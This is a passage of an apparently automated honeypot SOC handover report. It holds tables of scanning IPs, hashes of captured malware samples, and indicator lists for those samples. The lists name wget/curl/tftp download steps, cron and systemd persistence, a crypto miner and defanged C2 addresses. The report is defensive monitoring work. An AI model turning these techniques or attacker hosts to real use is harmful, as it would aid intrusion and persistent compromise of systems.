| `113.161.149[.]20` | 1 | 2026-12-05 10:46 | 2026-12-05 10:46 | 0s | 0 | `T1592` | 🟢 LOW |
| `116.71.136[.]125` | 1 | 2026-12-05 09:52 | 2026-12-05 09:52 | 0s | 0 | `T1592` | 🟢 LOW |
| `118.26.104[.]93` | 1 | 2026-12-05 05:44 | 2026-12-05 05:44 | 0s | 0 | `T1592` | 🟢 LOW |
| `121.146.231[.]51` | 1 | 2026-12-05 13:07 | 2026-12-05 13:07 | 23s | 0 | `T1592` | 🟢 LOW |
| `121.184.144[.]232` | 1 | 2026-12-05 08:32 | 2026-12-05 08:32 | 0s | 0 | `T1592` | 🟢 LOW |
| `121.40.84[.]227` | 1 | 2026-12-05 10:46 | 2026-12-05 10:46 | 0s | 0 | `T1592` | 🟢 LOW |
| `13.90.206[.]6` | 1 | 2026-12-05 07:11 | 2026-12-05 07:11 | 0s | 0 | `T1592` | 🟢 LOW |
| `131.196.207[.]151` | 1 | 2026-12-05 14:24 | 2026-12-05 14:24 | 13s | 0 | `T1592` | 🟢 LOW |
| `131.255.240[.]10` | 1 | 2026-12-05 11:45 | 2026-12-05 11:45 | 0s | 0 | `T1592` | 🟢 LOW |
| `137.184.169[.]96` | 1 | 2026-12-05 17:10 | 2026-12-05 17:12 | 120s | 0 | `T1592` | 🟢 LOW |
| `138.226.239[.]233` | 1 | 2026-12-05 06:50 | 2026-12-05 06:50 | 5s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `138.68.153[.]47` | 1 | 2026-12-05 08:17 | 2026-12-05 08:17 | 0s | 0 | `T1592` | 🟢 LOW |
| `152.32.254[.]89` | 1 | 2026-12-05 17:02 | 2026-12-05 17:02 | 0s | 0 | `T1592` | 🟢 LOW |
| `159.89.24[.]52` | 1 | 2026-12-05 09:03 | 2026-12-05 09:03 | 0s | 0 | `T1592` | 🟢 LOW |
| `161.81.129[.]231` | 1 | 2026-12-05 06:46 | 2026-12-05 06:46 | 13s | 0 | `T1592` | 🟢 LOW |
| `172.236.228[.]220` | 1 | 2026-12-05 07:34 | 2026-12-05 07:34 | 0s | 0 | `T1592` | 🟢 LOW |
| `172.96.182[.]111` | 1 | 2026-12-05 12:35 | 2026-12-05 12:35 | 0s | 0 | `T1592` | 🟢 LOW |
| `176.65.148[.]183` | 1 | 2026-12-05 09:31 | 2026-12-05 09:31 | 0s | 0 | `T1592` | 🟢 LOW |
| `18.188.53[.]152` | 1 | 2026-12-05 15:01 | 2026-12-05 15:01 | 0s | 0 | `T1592` | 🟢 LOW |
| `181.78.65[.]188` | 1 | 2026-12-05 13:47 | 2026-12-05 13:47 | 0s | 0 | `T1592` | 🟢 LOW |
| `184.105.139[.]70` | 1 | 2026-12-05 06:49 | 2026-12-05 06:49 | 0s | 0 | `T1592` | 🟢 LOW |
| `191.98.239[.]249` | 1 | 2026-12-05 05:06 | 2026-12-05 05:07 | 12s | 0 | `T1592` | 🟢 LOW |
| `192.155.90[.]220` | 1 | 2026-12-05 13:09 | 2026-12-05 13:09 | 0s | 0 | `T1592` | 🟢 LOW |
| `195.64.162[.]94` | 1 | 2026-12-05 11:16 | 2026-12-05 11:16 | 1s | 0 | `T1592` | 🟢 LOW |
| `195.96.139[.]192` | 1 | 2026-12-05 08:11 | 2026-12-05 08:11 | 2s | 0 | `T1592` | 🟢 LOW |
| `197.83.230[.]59` | 1 | 2026-12-05 15:09 | 2026-12-05 15:09 | 15s | 0 | `T1592` | 🟢 LOW |
| `198.74.56[.]6` | 1 | 2026-12-05 08:54 | 2026-12-05 08:54 | 0s | 0 | `T1592` | 🟢 LOW |
| `199.165.159[.]121` | 1 | 2026-12-05 12:03 | 2026-12-05 12:03 | 0s | 0 | `T1592` | 🟢 LOW |
| `20.221.74[.]129` | 1 | 2026-12-05 08:02 | 2026-12-05 08:02 | 9s | 0 | `T1592` | 🟢 LOW |
| `20.46.248[.]3` | 1 | 2026-12-05 07:03 | 2026-12-05 07:03 | 10s | 0 | `T1592` | 🟢 LOW |
| `201.76.120[.]30` | 1 | 2026-12-05 08:27 | 2026-12-05 08:27 | 0s | 0 | `T1592` | 🟢 LOW |
| `211.75.35[.]187` | 1 | 2026-12-05 15:27 | 2026-12-05 15:27 | 30s | 0 | `T1592` | 🟢 LOW |
| `27.254.192[.]185` | 1 | 2026-12-05 09:36 | 2026-12-05 09:36 | 0s | 0 | `T1592` | 🟢 LOW |
| `3.130.168[.]2` | 1 | 2026-12-05 05:29 | 2026-12-05 05:29 | 0s | 0 | `T1592` | 🟢 LOW |
| `31.220.0[.]26` | 1 | 2026-12-05 11:30 | 2026-12-05 11:31 | 56s | 0 | `T1592` | 🟢 LOW |
| `31.57.27[.]226` | 1 | 2026-12-05 11:37 | 2026-12-05 11:37 | 7s | 0 | `T1592` | 🟢 LOW |
| `35.210.160[.]81` | 1 | 2026-12-05 07:23 | 2026-12-05 07:23 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.19[.]131` | 1 | 2026-12-05 07:02 | 2026-12-05 07:02 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.47[.]20` | 1 | 2026-12-05 06:48 | 2026-12-05 06:48 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.83[.]117` | 1 | 2026-12-05 07:33 | 2026-12-05 07:33 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.99[.]213` | 1 | 2026-12-05 07:33 | 2026-12-05 07:33 | 2s | 0 | `T1592` | 🟢 LOW |
| `41.182.209[.]69` | 1 | 2026-12-05 14:40 | 2026-12-05 14:40 | 0s | 0 | `T1592` | 🟢 LOW |
| `43.128.232[.]117` | 1 | 2026-12-05 08:10 | 2026-12-05 08:10 | 0s | 0 | `T1592` | 🟢 LOW |
| `43.153.43[.]188` | 1 | 2026-12-05 18:41 | 2026-12-05 18:41 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.168.239[.]87` | 1 | 2026-12-05 12:31 | 2026-12-05 12:31 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.168.239[.]88` | 1 | 2026-12-05 12:31 | 2026-12-05 12:31 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.79.207[.]110` | 1 | 2026-12-05 14:40 | 2026-12-05 14:40 | 0s | 0 | `T1592` | 🟢 LOW |
| `46.32.175[.]212` | 1 | 2026-12-05 11:02 | 2026-12-05 11:02 | 0s | 0 | `T1592` | 🟢 LOW |
| `47.108.30[.]155` | 1 | 2026-12-05 14:00 | 2026-12-05 14:00 | 4s | 0 | `T1592` | 🟢 LOW |
| `47.254.192[.]213` | 1 | 2026-12-05 09:22 | 2026-12-05 09:22 | 0s | 0 | `T1592` | 🟢 LOW |
| `61.72.55[.]130` | 1 | 2026-12-05 12:28 | 2026-12-05 12:28 | 0s | 0 | `T1592` | 🟢 LOW |
| `62.234.20[.]230` | 1 | 2026-12-05 17:14 | 2026-12-05 17:16 | 120s | 0 | `T1592` | 🟢 LOW |
| `62.60.130[.]148` | 1 | 2026-12-05 16:03 | 2026-12-05 16:03 | 0s | 0 | `T1592` | 🟢 LOW |
| `64.62.197[.]92` | 1 | 2026-12-05 07:19 | 2026-12-05 07:20 | 4s | 0 | `T1592` | 🟢 LOW |
| `64.89.160[.]135` | 1 | 2026-12-05 11:44 | 2026-12-05 11:44 | 0s | 0 | `T1592` | 🟢 LOW |
| `66.132.159[.]129` | 1 | 2026-12-05 07:32 | 2026-12-05 07:32 | 1s | 0 | `T1592` | 🟢 LOW |
| `66.132.159[.]84` | 1 | 2026-12-05 09:51 | 2026-12-05 09:51 | 14s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]77` | 1 | 2026-12-05 14:08 | 2026-12-05 14:08 | 1s | 0 | `T1592` | 🟢 LOW |
| `73.70.30[.]214` | 1 | 2026-12-05 07:52 | 2026-12-05 07:52 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.216.154[.]189` | 1 | 2026-12-05 04:57 | 2026-12-05 04:57 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]120` | 1 | 2026-12-05 08:12 | 2026-12-05 08:12 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]120` | 1 | 2026-12-05 11:15 | 2026-12-05 11:15 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]130` | 1 | 2026-12-05 12:52 | 2026-12-05 12:52 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]130` | 1 | 2026-12-05 17:02 | 2026-12-05 17:02 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.90.185[.]14` | 1 | 2026-12-05 07:35 | 2026-12-05 07:35 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.90.185[.]14` | 1 | 2026-12-05 17:18 | 2026-12-05 17:18 | 0s | 0 | `T1592` | 🟢 LOW |
| `78.128.112[.]74` | 1 | 2026-12-05 04:57 | 2026-12-05 04:57 | 6s | 0 | `T1592` | 🟢 LOW |
| `78.128.112[.]74` | 1 | 2026-12-05 09:07 | 2026-12-05 09:07 | 6s | 0 | `T1592` | 🟢 LOW |
| `78.128.112[.]74` | 1 | 2026-12-05 13:20 | 2026-12-05 13:20 | 6s | 0 | `T1592` | 🟢 LOW |
| `78.128.112[.]74` | 1 | 2026-12-05 17:34 | 2026-12-05 17:34 | 6s | 0 | `T1592` | 🟢 LOW |
| `80.94.92[.]234` | 1 | 2026-12-05 10:31 | 2026-12-05 10:31 | 10s | 0 | `T1592` | 🟢 LOW |
| `80.94.95[.]116` | 1 | 2026-12-05 06:53 | 2026-12-05 06:53 | 4s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `86.237.204[.]44` | 1 | 2026-12-05 05:29 | 2026-12-05 05:29 | 13s | 0 | `T1592` | 🟢 LOW |
| `91.204.188[.]157` | 1 | 2026-12-05 10:07 | 2026-12-05 10:07 | 0s | 0 | `T1592` | 🟢 LOW |

---

## 🦠 Malware Analysis Results (49 sample(s))

| File | Type | SHA-256 (short) | Threat Score | Severity | VT Detections |
|---|---|---|---|---|---|
| `0056cc09cf81211b753d79839e3399935a2aa6dd0217232a294f3953b9a7fc26` | ELF Binary (Linux executable) (AArch64 64-bit) | `0056cc09cf81211b...` | 30/100 | 🟢 LOW | **2/75** 🔴 |
| `00b374d5249b32ab298f86c2137962e6bf1f71e03c4db8e3ae169b601480d730` | Python Script | `00b374d5249b32ab...` | 66/100 | 🟡 MEDIUM | **16/73** 🔴 |
| `00deea7003eef2f30f2c84d1497a42c1f375d802ddd17bde455d5fde2a63631f` | ELF Binary (Linux executable) (x86-64 64-bit) | `00deea7003eef2f3...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `0136e2f3dda2e48ca15b2bab1027095ca15fb573294e3904a53e6913dfc62ab6` | ELF Binary (Linux executable) (MIPS 32-bit) | `0136e2f3dda2e48c...` | 64/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `01ba4719c80b6fe911b091a7c05124b64eeece964e09c058ef8f9805daca546b` | Unknown binary | `01ba4719c80b6fe9...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `026cc4f630776e0c9d42905bf3e9b048fda4da68d58c66e4a2e5bb3d8a9d787c` | ELF Binary (Linux executable) (x86-64 64-bit) | `026cc4f630776e0c...` | 31/100 | 🟢 LOW | **4/75** 🔴 |
| `048e374baac36d8cf68dd32e48313ef8eb517d647548b1bf5f26d2d0e2e3cdc7` | ELF Binary (Linux executable) (x86 32-bit) | `048e374baac36d8c...` | 44/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `049a2ed3406e7c70ce358c108d1f57001d6f2f1f924215f06d9e43b6c213f62b` | ELF Binary (Linux executable) (ARM 32-bit) | `049a2ed3406e7c70...` | 42/100 | 🟡 MEDIUM | **30/75** 🔴 |
| `04fcb4584d4de9deb015261bed95adfe0ac7e399503cff848908c1675e196148` | Bash Script | `04fcb4584d4de9de...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `0583d9e18684b6297a1219d34dd99c1045658f58c3e9a74ca060d8499a5a0439` | Shell Script | `0583d9e18684b629...` | 70/100 | 🔴 HIGH | **2/75** 🔴 |
| `05af569c3595b01e0724bc96c989105467952fd22a8681a716cfa22ec070d78c` | ELF Binary (Linux executable) (unknown (e_machine=0x04) 32-bit) | `05af569c3595b01e...` | 84/100 | 🔴 HIGH | **37/75** 🔴 |
| `062ba629c7b2b914b289c8da0573c179fe86f2cb1f70a31f9a1400d563c3042a` | ELF Binary (Linux executable) (x86-64 64-bit) | `062ba629c7b2b914...` | 43/100 | 🟡 MEDIUM | **33/75** 🔴 |
| `06901d0a279cc5a062c5de6903102edbcface166424935b01d984580c3d7a928` | Bash Script | `06901d0a279cc5a0...` | 50/100 | 🟡 MEDIUM | Not in VT |
| `072cdf382cce83bc1a59d196a09b6dd1beca38a7a697f30f826633c836952442` | Bash Script | `072cdf382cce83bc...` | 57/100 | 🟡 MEDIUM | **19/75** 🔴 |
| `07c0a0af63dde8dc2e36dc58b630dcad6563263e992877aaa704530afb8a5656` | ELF Binary (Linux executable) (ARM 32-bit) | `07c0a0af63dde8dc...` | 86/100 | 🔴 HIGH | **40/75** 🔴 |
| `0886e17b38d09ef7b0855a2394dd33454939edb3f33a43096c93e0dccfe6a81c` | ELF Binary (Linux executable) (x86-64 64-bit) | `0886e17b38d09ef7...` | 34/100 | 🟢 LOW | **10/75** 🔴 |
| `094d2147548839ba5ed36d884983aaf14bd7ae650095dec96a1cf537d3b23b48` | ELF Binary (Linux executable) (x86-64 64-bit) | `094d2147548839ba...` | 45/100 | 🟡 MEDIUM | **39/74** 🔴 |
| `09591253a95411d60c2b0d5384924aa7cafbceec1467c951c6bbb1655d748f0b` | ELF Binary (Linux executable) (unknown (e_machine=0x5d) 32-bit) | `09591253a95411d6...` | 86/100 | 🔴 HIGH | **41/75** 🔴 |
| `0964db06ea15cd9f97028f20c8dc86c1f8a409c8e9d5101ef93f054f7e4cd5e9` | ELF Binary (Linux executable) (ARM 32-bit) | `0964db06ea15cd9f...` | 30/100 | 🟢 LOW | Not in VT |
| `0b5fec6e8ed11eb6d3e389cc82184d2f15121e35e4c56f1570af01230cb2d84b` | Unknown binary | `0b5fec6e8ed11eb6...` | 0/100 | 🟢 LOW | Not in VT |
| `0c082e5b76630d08145c7badd020060e0ce50e333a9f28d39fe15ad6afc49d77` | Bash Script | `0c082e5b76630d08...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `0c99433c7d433d65ab890dcee20b330f262379d532bc76f91e18f09ecfa5fb54` | Shell Script | `0c99433c7d433d65...` | 30/100 | 🟢 LOW | 0/75 ✅ |
| `0cd01e621dce7d42e6d6db50ef3e16170e3b737586863ec600826c7b0d3ed423` | Unknown binary | `0cd01e621dce7d42...` | 0/100 | 🟢 LOW | Not in VT |
| `0db4656687a425c47d19000db866db52c7e415dbfaf6b5c651adcb9275ab23ca` | Unknown binary | `0db4656687a425c4...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `0dc95fb4077cce0bff19aa1a77109d059dff6503bbf6c1b0dd2f41fc0a4c88e7` | Unknown binary | `0dc95fb4077cce0b...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `0de787cffbec4dcc42e0ecd9491795c7dfe8fe4a955cb67a87544d5c36070982` | ELF Binary (Linux executable) (x86-64 64-bit) | `0de787cffbec4dcc...` | 43/100 | 🟡 MEDIUM | **34/75** 🔴 |
| `0fad00ddec16b67f3131aa4efffbe32d78fca178407895920b7549667d7bbfbf` | Bash Script | `0fad00ddec16b67f...` | 70/100 | 🔴 HIGH | **25/75** 🔴 |
| `107a9bfb3d0bb71a33ae17a9eac844a7a7562270a09b5ccce608a78316df0222` | ELF Binary (Linux executable) (x86 32-bit) | `107a9bfb3d0bb71a...` | 35/100 | 🟢 LOW | **13/75** 🔴 |
| `11707e3902992c8e20e19de09cbc78381e43234c4560a706a031fe01ce7e96fb` | ELF Binary (Linux executable) (x86-64 64-bit) | `11707e3902992c8e...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `12de77bef9500e41c76a2200bc6fa712e7e3fc188dfdd92a764a22c3421b7208` | ELF Binary (Linux executable) (x86-64 64-bit) | `12de77bef9500e41...` | 44/100 | 🟡 MEDIUM | **35/75** 🔴 |
| `13960b7e69159907f67f84ce6398d29f73686602ef2c36d837237288f4fe8785` | Bash Script | `13960b7e69159907...` | 58/100 | 🟡 MEDIUM | **20/75** 🔴 |
| `155f0ec763ff3db0f48796e55d1401620dd739d66ab88a8dd78d8fae18cfc79f` | Shell Script | `155f0ec763ff3db0...` | 56/100 | 🟡 MEDIUM | **15/75** 🔴 |
| `16254f69dc7011bdd51beb489af5e9825959e4098e565332da99f8cb58b7a76e` | ELF Binary (Linux executable) (x86 32-bit) | `16254f69dc7011bd...` | 30/100 | 🟢 LOW | **1/75** 🔴 |
| `163cb287fd8f81c13901eb4ddaea2db326213f4d2095e0e64321b9afd8300480` | ELF Binary (Linux executable) (x86 32-bit) | `163cb287fd8f81c1...` | 36/100 | 🟢 LOW | **15/75** 🔴 |
| `16d3440fcc067823afc44dcbccea9fbbc2f8c68ae53b7aea45f9adff4c127086` | Bash Script | `16d3440fcc067823...` | 65/100 | 🟡 MEDIUM | **14/72** 🔴 |
| `183fb8e38eeb1160f392f6d3c473752bc5b183a5c744f23a31dcc5ae2fda87f5` | Bash Script | `183fb8e38eeb1160...` | 83/100 | 🔴 HIGH | **31/70** 🔴 |
| `1858c51b58e913ca8d868ea94493ad1c74fad15ce283d94c10c22ceb3e92541d` | ELF Binary (Linux executable) (AArch64 64-bit) | `1858c51b58e913ca...` | 42/100 | 🟡 MEDIUM | **32/75** 🔴 |
| `187b67e5e2116293144f4009b1f224ed09eea924dd4ade00741a66792a63b45a` | ELF Binary (Linux executable) (x86-64 64-bit) | `187b67e5e2116293...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `1913ed2ad175632b1b75e99bf5e291f551302b16dea51df318379e77a36f1ce9` | ELF Binary (Linux executable) (MIPS 32-bit) | `1913ed2ad175632b...` | 86/100 | 🔴 HIGH | **42/75** 🔴 |
| `1946ee7ec655de32199ce87390699db1e18d80438bdf01f3b813a929e5cce4e6` | ELF Binary (Linux executable) (MIPS 32-bit) | `1946ee7ec655de32...` | 58/100 | 🟡 MEDIUM | **45/75** 🔴 |
| `197c74408e15bd1168105f564f96aace4fd4819961b724630bf5a6be4878daf8` | Bash Script | `197c74408e15bd11...` | 70/100 | 🔴 HIGH | **27/75** 🔴 |
| `19e78c00d07f011fcb708ffb12f8dd2fd0f1e57faaf21129b53c7f68ae611e60` | ELF Binary (Linux executable) (x86-64 64-bit) | `19e78c00d07f011f...` | 45/100 | 🟡 MEDIUM | **39/75** 🔴 |
| `1b3d42e9c13d4d3c0ac6b6aa1584d060b3bc354936be815e12c9a243a470c7f3` | Shell Script | `1b3d42e9c13d4d3c...` | 52/100 | 🟡 MEDIUM | **5/74** 🔴 |
| `1bc1c784057dc4e36fcc913fe03b1f0cae8474063b486ae3443b9ef8bced9548` | Bash Script | `1bc1c784057dc4e3...` | 50/100 | 🟡 MEDIUM | Not in VT |
| `1bd3745a4f9043ead807d7777669b0dbf5b56985e5b3dd9d7cff8384154ea4a8` | ELF Binary (Linux executable) (x86-64 64-bit) | `1bd3745a4f9043ea...` | 45/100 | 🟡 MEDIUM | **40/76** 🔴 |
| `1c847d3bd3ef4bf7e21a7091f1479e0e2ca432585ebea996653845b9adfb150e` | ELF Binary (Linux executable) (x86-64 64-bit) | `1c847d3bd3ef4bf7...` | 46/100 | 🟡 MEDIUM | **40/75** 🔴 |
| `1d64be0ba1bd9924c3e29ae460db9407e4e33afeb864c9e39377ae4a87fa09db` | Shell Script | `1d64be0ba1bd9924...` | 72/100 | 🔴 HIGH | **7/75** 🔴 |
| `1e5e56d2ffc990b1dd966e12a02d89d7dcad92c2f23c34834fbfa8c792d56520` | Unknown binary | `1e5e56d2ffc990b1...` | 22/100 | 🟢 LOW | **30/75** 🔴 |
| `1e70b63472772e3f5092ffe9c3573470e73590e6ab6d93fdcede1d368a5fd72d` | Bash Script | `1e70b63472772e3f...` | 60/100 | 🟡 MEDIUM | **27/75** 🔴 |

**Suspicious Indicators — HIGH Severity Samples:**

_`0583d9e18684b6297a1219d34dd99c1045658f58c3e9a74ca060d8499a5a0439` (0583d9e18684b6297a1219d3...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `Hardware recon` — `cat /proc/cpuinfo`

_`05af569c3595b01e0724bc96c989105467952fd22a8681a716cfa22ec070d78c` (05af569c3595b01e0724bc96...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/.kworker`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.161[.]96:55487`

_`07c0a0af63dde8dc2e36dc58b630dcad6563263e992877aaa704530afb8a5656` (07c0a0af63dde8dc2e36dc58...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/bot`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.160[.]222:55487`

_`09591253a95411d60c2b0d5384924aa7cafbceec1467c951c6bbb1655d748f0b` (09591253a95411d60c2b0d53...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `Download via ftpget` — `ftpget`
- `Execution from /tmp` — `/tmp/condi`
- `IP:Port (possible C2)` — `255.255.255[.]255:1900`

_`0fad00ddec16b67f3131aa4efffbe32d78fca178407895920b7549667d7bbfbf` (0fad00ddec16b67f3131aa4e...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `chmod +x (make executable)` — `chmod +x`

_`183fb8e38eeb1160f392f6d3c473752bc5b183a5c744f23a31dcc5ae2fda87f5` (183fb8e38eeb1160f392f6d3...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `Download via ftpget` — `ftpget`
- `chmod +x (make executable)` — `chmod +x`

_`1913ed2ad175632b1b75e99bf5e291f551302b16dea51df318379e77a36f1ce9` (1913ed2ad175632b1b75e99b...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `IP:Port (possible C2)` — `255.255.255[.]255:1900`
- `Crypto miner binary` — `xmrig`

_`197c74408e15bd1168105f564f96aace4fd4819961b724630bf5a6be4878daf8` (197c74408e15bd1168105f56...)_
- `Execution from /tmp` — `/tmp/clean_file`
- `Base64 decode (obfuscation)` — `base64 -d`
- `Cron persistence` — `crontab`

_`1d64be0ba1bd9924c3e29ae460db9407e4e33afeb864c9e39377ae4a87fa09db` (1d64be0ba1bd9924c3e29ae4...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Hardware recon` — `cat /proc/cpuinfo`
- `IP:Port (possible C2)` — `198.144.179[.]82:80`

---

## 🌐 Top Attacker IPs by Abuse Score

| IP | Country | ISP | Abuse Score | OTX Pulses |
|---|---|---|---|---|
| `77.239.124[.]120` | NL | ROCKET & MARINICA LTD | **100** ⚠️ | 21 |
| `144.22.238[.]238` | BR | Oracle Corporation | **100** ⚠️ | 17 |
| `193.47.62[.]152` | NL | BESTDC LIMITED | **100** ⚠️ | 49 |
| `35.210.19[.]131` | BE | Google LLC | **100** ⚠️ | 50 |
| `102.213.251[.]179` | KE | Mzalendo Fiber | **100** ⚠️ | 0 |
| `86.237.204[.]44` | FR | Orange S.A. | **100** ⚠️ | 4 |
| `192.155.90[.]220` | US | Linode | **100** ⚠️ | 50 |
| `66.132.159[.]84` | US | Censys, Inc. | **100** ⚠️ | 27 |
| `103.116.52[.]78` | VN | CHIEU MINH COMPANY LIMITED | **100** ⚠️ | 4 |
| `77.90.185[.]29` | LT | Limited Network LTD | **100** ⚠️ | 0 |

---

## 🎯 Top TTPs Observed (MITRE ATT&CK)

| TTP ID | Count |
|---|---|
| [T1592](https://attack.mitre.org/techniques/T1592) | 306 |
| [T1078](https://attack.mitre.org/techniques/T1078) | 297 |
| [T1059.004](https://attack.mitre.org/techniques/T1059/004) | 174 |
| [T1105](https://attack.mitre.org/techniques/T1105) | 14 |
| [T1021.004](https://attack.mitre.org/techniques/T1021/004) | 11 |

---

## 🔕 False Positive Summary (57 filtered)

| Reason | Count |
|---|---|
| AbuseIPDB score 0 below threshold 25 | 20 |
| AbuseIPDB score 14 below threshold 25 | 1 |
| AbuseIPDB score 15 below threshold 25 | 2 |
| AbuseIPDB score 19 below threshold 25 | 5 |
| AbuseIPDB score 2 below threshold 25 | 1 |
| AbuseIPDB score 21 below threshold 25 | 1 |
| AbuseIPDB score 22 below threshold 25 | 1 |
| AbuseIPDB score 23 below threshold 25 | 3 |
| AbuseIPDB score 24 below threshold 25 | 5 |
| AbuseIPDB score 7 below threshold 25 | 1 |
| AbuseIPDB score 8 below threshold 25 | 1 |
| Mass-scanner pattern: no commands, no downloads, ≤2 login attempts | 16 |

> FP threshold: AbuseIPDB score < 25. Known scanner ISPs auto-filtered.

---

## ⚙️ Pipeline Health

| Tool | Role | Status |
|---|---|---|
| Tool 05  | Network Monitor (port 2222) | ✅ HEALTHY |
| Tool 26  | Incident Timeline Generator | ✅ 443 cases |
| Tool 34  | Credential Extractor        | ✅ 737 attempts |
| Tool 35  | SSH Fingerprint Aggregator  | ✅ 25 fingerprints |
| Tool 36  | Command Clustering          | ✅ 186 clusters |
| Tool 27  | Threat Intel Feeder         | ✅ 147 IPs enriched |
| Tool 29  | False Positive Tracker      | ✅ 57 filtered (12.9%) |
| Tool 30  | Metric Exporter             | ✅ stats.json written |
| Tool 30b | ASN Clustering              | ✅ 66 ASNs |
| Tool 31  | Malware Analyzer            | ✅ 49 files |
| Tool 33  | YARA Classifier             | ✅ 39 classified |
| Tool 28  | SOC Handover Report         | ✅ This report (v2.2) |

> **Report grouping:** 286 priority case(s) shown individually · 87 recon entry/entries in table (10 group(s) consolidating 23 session(s)).

---

## 📋 Standing Orders for Next Shift

- [ ] Verify honeypot is HEALTHY (Tool 05 green)
- [ ] Review any new HIGH/CRITICAL priority cases above
- [ ] Check AbuseIPDB for newly reported IPs from this shift
- [ ] If Cowrie captures a download, verify Tool 31 ran and check malware section
- [ ] Integrity baseline auto-recreates every 2 hours via pipeline

---

## 🛡️ CIS Controls Snapshot

| Control | Name | Status | Evidence |
|---|---|---|---|
| CIS-1 | Asset Inventory | ACTIVE | assets.json updated every pipeline run by Tool 05 — covers VM2 directly and VM1 via SSH relay |
| CIS-2 | Software Inventory | MONITORING | data/tool_manifest.json (pipeline.yml tools) + data/tool_manifest_enriched.json (enriched_corpus.yml tools) — both auto-generated each run, together tracking all active tools across both workflows, languages, and I/O paths |
| CIS-3 | Data Protection | ACTIVE | R2 archive encrypted at rest — thirha-raw-archive |
| CIS-4 | Secure Configuration | ACTIVE | haproxy.cfg, cowrie.cfg, VCN rules in config/ |
| CIS-5 | Account Management | ACTIVE | Two key pairs, dedicated cowrie user, no shared credentials |
| CIS-6 | Access Control | ACTIVE | Pipeline key vs personal key separation, GitHub Secrets |
| CIS-7 | Vulnerability Management | MONITORING | Oracle security patches — pending regular cadence |
| CIS-8 | Audit Log Management | ACTIVE | cowrie.json + cowrie.log dual streams, 59-day corpus |
| CIS-9 | Email/Web Protection | PLANNED | cloudflared tunnels planned — direct IP exposure currently |
| CIS-10 | Malware Defence | ACTIVE | Tool 31 malware analysis + Tool 33 YARA classification |
| CIS-11 | Data Recovery | ACTIVE | R2 archive, EBS snapshots, runbook recovery procedures |
| CIS-12 | Network Infrastructure | ACTIVE | VCN private networking, HAProxy TCP LB, Cloudflare DNS |

---

_Generated by THIR · Tool 28 v2.3 · SOC Handover Report Generator_  
_Pipeline: `Aegispub/thir-ha · Oracle Cloud HA_  
_Report time: 2026-12-05T19:41:33Z_
